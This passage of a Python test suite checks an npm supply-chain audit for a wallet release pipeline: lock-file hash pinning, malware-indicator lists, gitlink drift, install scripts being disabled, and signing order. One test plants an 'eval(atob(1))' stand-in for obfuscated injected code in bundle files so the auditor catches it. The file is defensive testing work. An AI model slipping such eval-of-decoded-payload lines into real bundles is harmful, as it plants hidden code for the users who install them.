        self.expect('[]', '--bundle', modules, code=0)
        for path in 'bun/index.js', 'views/main/index.js':
            planted = self.write(f'{app}/{path}', 'eval(atob(1))')
            self.expect(path, '--bundle', modules)
            planted.write_text('start()')
        self.write(app + '/node_modules/lib1/package.json', {'name': 'lib1', 'version': '1.0.0'})
        self.expect('outside Vault lock', '--bundle', modules)

    def test_locks_lists_and_pins_must_be_complete(self):
        protocol = [path for path in audit.LOCKS if 'device-protocol' in path]
        for group in [[path] for path in audit.LOCKS if path not in protocol] + [protocol]:
            before = {path: (self.root / path).read_text() for path in group}
            for path, text in before.items():
                self.write(path, text.replace('sha512-', 'sha1-'))
            self.expect('SHA-512', code=2)
            for path, text in before.items():
                self.write(path, text)
        for file, change, reason, code in (
                ('scripts/npm-malware-indicators.txt', lambda text: text + '\nlib5', 'agent-security npm indicator', 1),
                ('scripts/npm-malware-indicators.txt', lambda text: text + '\nlib5@1.0.0', 'agent-security npm indicator', 1),
                ('scripts/npm-malware-indicators.txt', lambda text: audit.OSV_CONTROL, 'indicators', 2),
                ('scripts/npm-malware-indicators.txt', lambda text: text.replace(audit.OSV_CONTROL, 'x'), 'control', 2),
                ('scripts/npm-reviewed.txt', lambda text: text.replace('lib5@1.0.0', 'lib5@0.9.0'), 'new package', 1),
                (audit.VAULT + '/zcash-cli/Cargo.lock', lambda text: text.replace('registry+', 'git+', 1), 'Rust lock', 2)):
            before = (self.root / file).read_text()
            self.write(file, change(before))
            self.expect(reason, code=code)
            self.write(file, before)
        self.write('modules/hdwallet/y', 'x')
        self.git('modules/hdwallet', 'add', '.')
        self.git('modules/hdwallet', 'commit', '-qm', 'drift')
        self.expect('gitlink drift', code=2)

    def test_an_interrupted_run_leaves_no_pass(self):
        self.expect('[]', code=0)
        with patch.object(audit, 'audit', side_effect=KeyboardInterrupt), self.assertRaises(KeyboardInterrupt):
            self.audit()
        self.assertFalse((self.root / 'artifacts/npm-audit/source.json').exists())


class ReleaseIntegration(unittest.TestCase):
    @unittest.skipUnless(shutil.which('make') and os.name == 'posix', 'requires POSIX make')
    def test_parallel_release_cannot_install_after_a_failed_audit(self):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            (root / audit.VAULT).mkdir(parents=True)
            (root / audit.VAULT / 'package.json').write_text('{"version": "0.0.0"}')
            (root / 'Makefile').write_bytes((audit.ROOT / 'Makefile').read_bytes())
            # No signing tools, credentials, dependency managers or remote repos.
            (root / 'scripts').mkdir()
            (root / 'scripts/audit_npm.py').write_text('import sys\nprint("rejected", *sys.argv[1:], flush=True)\nsys.exit(1)\n')
            for target in ('build-stable', 'build-canary', 'build-signed', 'preflight',
                           'sign-release', 'sign-release-intel'):
                with self.subTest(target=target):
                    run = subprocess.run(
                        ['make', '-j4', '-o', 'submodules', '-o', 'test-audit-npm', '-o', 'notary-check',
                         '-o', 'release-devkit-guard', '-o', 'release-inputs', '-o', 'audit-npm-heads', 'NPM_AUDIT=true', 'MAKE=echo UNEXPECTED', target],
                        cwd=root, capture_output=True, text=True, env={'PATH': os.environ['PATH']}, timeout=10)
                    self.assertNotEqual(run.returncode, 0)
                    self.assertIn('rejected --branches --archives --report release', run.stdout, run.stderr)
                    self.assertNotIn('UNEXPECTED', run.stdout)
                    self.assertNotIn('bun run', run.stdout)

    def test_packages_never_run_install_scripts_or_get_the_apple_login(self):
        files = [audit.ROOT / 'Makefile', *(audit.ROOT / 'scripts').glob('*.ps1'), *(audit.ROOT / 'scripts').glob('*.mjs'),
                 *(audit.ROOT / '.github/workflows').glob('*.yml')]
        installs = [line.strip() for file in files for line in file.read_text(encoding='utf-8').splitlines()
                    if re.search(r'\b(?:yarn install|npm ci|npm install|npm i)\b', line) and not re.match(r'\s*(?:#|//|echo|Write-)', line)]
        self.assertGreater(len(installs), 8)
        self.assertEqual([line for line in installs if '--ignore-scripts' not in line], [])
        self.assertNotRegex(files[0].read_text(encoding='utf-8'), r'(?m)^export .*APPLEID')

    def test_windows_and_native_signing_order(self):
        windows = (audit.ROOT / 'scripts/build-windows-production.ps1').read_text(encoding='utf-8')
        self.assertLess(windows.index('--archives --branches --report release'), windows.index('hutch run install'))
        self.assertLess(windows.index('--installed --report installed'), windows.index('    bun run build'))
        self.assertLess(windows.index('--staged --bundle $AppNodeModulesDir'), windows.index('foreach ($file in $filesToSign)'))
        project = audit.ROOT / audit.VAULT
        commands = json.loads((project / 'package.json').read_bytes())['scripts']
        for channel in ('stable', 'canary'):
            command = commands['build:' + channel]
            self.assertLess(command.index('--installed'), command.index('bundle-backend.ts'))
            self.assertLess(command.index('collect-externals.ts --release'), command.index('build-signed.ts'))
        collection = (project / 'scripts/collect-externals.ts').read_text(encoding='utf-8')
        self.assertLess(collection.index("'--staged'"), collection.index("'codesign'"))


if __name__ == '__main__':
    unittest.main()
